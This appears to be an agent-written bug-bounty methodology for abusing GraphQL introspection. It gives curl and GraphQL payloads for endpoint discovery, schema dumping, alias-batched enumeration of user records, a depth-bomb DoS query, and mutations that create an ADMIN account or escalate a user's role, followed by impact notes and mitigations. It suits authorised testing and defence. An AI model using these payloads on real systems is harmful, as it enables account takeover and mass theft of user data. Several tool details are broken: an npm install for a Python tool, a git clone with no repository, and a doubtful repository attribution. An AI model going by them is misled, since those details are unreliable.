# GraphQL Introspection Abuse & Attack Surface Enumeration

**Category:** API Security
**Sub-Category (if any):** GraphQL
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: GraphQL endpoint testing is explicitly in scope; introspection queries do not modify data.
- Legal note: [Reference to internal rule]^[Rule-10]

## 2. Overview
GraphQL introspection allows clients to query a schema's types, fields, arguments, and directives via the `__schema` meta-field. When left enabled in production, introspection effectively hands an attacker the entire API surface — every query, mutation, subscription, and their parameters — with zero authentication. This information enables targeted attacks: locating unauthenticated mutations, finding IDOR-vulnerable fields, identifying deprecated/weak fields, discovering undocumented endpoints, and crafting alias-based batching attacks or depth-based denial-of-service. Introspection alone is rarely a critical finding (Rule-10), but it is a force multiplier when chained with authorization flaws, injection points, or business logic bugs. Tools like clairvoyance can reconstruct a full schema even when introspection is partially disabled by guessing field names.

## 3. Required Tools & Versions
| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| graphql-cop | v1.1.0 | `npm install -g graphql-cop` | [Link][^graphql-cop-source] |
| clairvoyance | v0.5.0 | `pip install clairvoyance` | [Link][^clairvoyance-source] |
| inql | v4.0.0 | `git clone && python setup.py install` | [Link][^inql-source] |
| Burp Suite Professional | v2024.1 | N/A (commercial) | [Link][^burp-source] |
| Python 3 | v3.11+ | system package manager | [Link][^python-source] |
| cURL | v7.88+ | system package manager | [Link][^curl-source] |

## 4. Step-by-Step Procedure

### Phase 1 — Introspection Probe
1. Discover GraphQL endpoints (common paths):
   ```bash
   for path in /graphql /v1/graphql /api/graphql /graph /gql /query /api; do
     curl -s -o /dev/null -w "%{http_code}" "https://target.com${path}" -d '{"query":"{__typename}"}' -H "Content-Type: application/json"
     echo " -> $path"
   done
   ```
2. Send a full introspection query:
   ```graphql
   query IntrospectionQuery {
     __schema {
       types {
         name
         fields {
           name
           type {
             name
             kind
             ofType { name kind }
           }
         }
       }
       queryType { name }
       mutationType { name }
       subscriptionType { name }
       directives { name location }
     }
   }
   ```
   ```bash
   curl -s https://target.com/graphql \
     -H "Content-Type: application/json" \
     -d '{"query":"query IntrospectionQuery{__schema{types{name fields{name type{name kind ofType{name kind}}}}}queryType{name}mutationType{name}subscriptionType{name}directives{name location}}"}'
   ```
3. If introspection is disabled, try:
   - `?query=` query-string fallback
   - GET requests: `GET /graphql?query={__schema{types{name}}}`
   - Alternative queries that still leak schema:
     ```graphql
     {__type(name:"Query"){name fields{name}}}
     {__schema{queryType{name fields{name}}}}
     ```

### Phase 2 — Schema Reconstruction with Clairvoyance
4. When introspection is blocked but field errors leak valid names, use clairvoyance:
   ```bash
   clairvoyance https://target.com/graphql -o schema.json
   clairvoyance https://target.com/graphql --headers "Authorization: Bearer <token>" -o schema.json
   ```
   clairvoyance works by sending single-field queries and inferring valid names from error messages — it can reconstruct a large portion of the schema without `__schema`.

### Phase 3 — Attack Surface Enumeration
5. Parse the schema to identify:
   - Mutations without auth: search for mutation fields that lack an auth argument.
   - IDOR-prone fields: look for `userId`, `accountId`, `documentId`, `email` as arguments.
   - Deprecated fields: `isDeprecated: true` fields often have weak validation.
   - Sensitive data leaks: user emails, password hashes, internal IDs.
6. Test unauthenticated mutations:
   ```graphql
   mutation {
     resetPassword(email: "attacker@test.com") {
       success
       token
     }
   }
   ```
   ```bash
   curl -s https://target.com/graphql \
     -H "Content-Type: application/json" \
     -d '{"query":"mutation { resetPassword(email: \"attacker@test.com\") { success token } }"}'
   ```

### Phase 4 — Alias-Based Batching (IDOR via alias)
7. Exploit the ability to run multiple queries in a single request via aliases:
   ```graphql
   query {
     profile1: user(id: 1) { email role }
     profile2: user(id: 2) { email role }
     profile3: user(id: 3) { email role }
     profile4: user(id: 4) { email role }
     profile5: user(id: 5) { email role }
   }
   ```
   This bypasses naive rate-limiting and allows mass enumeration of user data in a single HTTP request.

### Phase 5 — Depth-Bomb DoS Testing
8. Send a deeply nested query to test for query-depth bombs (with caution — DoS potential):
   ```graphql
   query depthBomb {
     user {
       posts { comments { user { posts { comments { user { name } } } } } }
     }
   }
   ```
   Note: Only test depth bombs if the bug bounty program explicitly allows DoS simulation. Otherwise, report theoretically.

### Phase 6 — Authorization Bypass on Mutations
9. Attempt unauthenticated mutations with common operations:
   ```graphql
   mutation {
     createUser(input: {email: "test@test.com", password: "Hacked123!", role: ADMIN}) {
       id
       token
     }
   }
   ```
10. Attempt privilege escalation:
    ```graphql
    mutation {
      updateUserRole(userId: 1, role: ADMIN) {
        success
      }
    }
    ```

> **Tip:** Many GraphQL endpoints return descriptive error messages that reveal valid field names even when introspection is fully disabled. Look for `"Cannot query field \"xyz\" on type \"Query\""` — these errors effectively act as a partial schema oracle. Gather all field names from error messages over multiple requests.

## 5. Verification & Validation
- If introspection is enabled, the returned JSON will contain a `data.__schema` object with one entry per type. Save the full schema to a file (typically 50KB–5MB).
- For clairvoyance: confirm it returns >50% of the expected type coverage by cross-referencing with documented API fields.
- For batching IDOR: demonstrate in a single request that you can enumerate records belonging to different users, proving the endpoint lacks authorization checks.
- Capture: (a) the raw introspection query and response, (b) the reconstructed schema, (c) a working alias-batch request with results for multiple users.

## 6. Impact Assessment
- **CWE:** CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor) — introspection alone. CWE-284 (Improper Access Control) — when chained with IDOR via aliases.
- **CVSS v3.1:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N) — introspection only. 8.6 (AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N) — when chained with data-exfiltrating queries or mutations.
- **Real-world consequences:** Introspection alone enables shotgun-approach attacks. Chained with a missing auth check on a mutation, attackers have created admin accounts, exfiltrated entire user databases, and triggered server-side SSRF via mutation arguments.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Disable introspection in production (`ApolloServer` → `introspection: false`, GraphQL Yoga → `introspection: false`). Restrict the endpoint by IP or add authentication to the schema endpoint.
- **Long-term:** Implement query depth limiting, query cost analysis, allow-listed queries (persisted queries only), and rate-limiting per user. Never accept cost-free queries for production APIs. Use `graphql-shield` or custom middleware to enforce authorization on every resolver.

## 8. Rule Mapping
| Internal Rule ID | Description |
|------------------|-------------|
| Rule-10 | NEVER SUBMIT: introspection alone — An open schema without demonstrated abuse chain is a low-priority information leak, not a bounty finding. |
| Rule-10 | Conditionally valid with chain — Introspection combined with an exploitable mutation, IDOR, or data leak is a valid submission. |

## 9. References
[^1]: GraphQL — Introspection specification. https://spec.graphql.org/June2018/#sec-Introspection (accessed 2026-07-06).
[^2]: clairvoyance — GraphQL schema brute-force tool. https://github.com/nicholasaleks/clairvoyance (accessed 2026-07-06).
[^3]: graphql-cop — GraphQL security testing toolkit. https://github.com/dolevf/graphql-cop (accessed 2026-07-06).
[^4]: inql — Burp extension for GraphQL. https://github.com/nccgroup/inql (accessed 2026-07-06).
[^graphql-cop-source]: https://github.com/dolevf/graphql-cop (accessed 2026-07-06).
[^clairvoyance-source]: https://github.com/nicholasaleks/clairvoyance (accessed 2026-07-06).
[^inql-source]: https://github.com/nccgroup/inql (accessed 2026-07-06).
[^burp-source]: https://portswigger.net/burp (accessed 2026-07-06).
[^python-source]: https://www.python.org/ (accessed 2026-07-06).
[^curl-source]: https://curl.se/ (accessed 2026-07-06).
[^Rule-10]: Internal policy on introspection submissions — alone is not actionable; requires an exploitation chain.
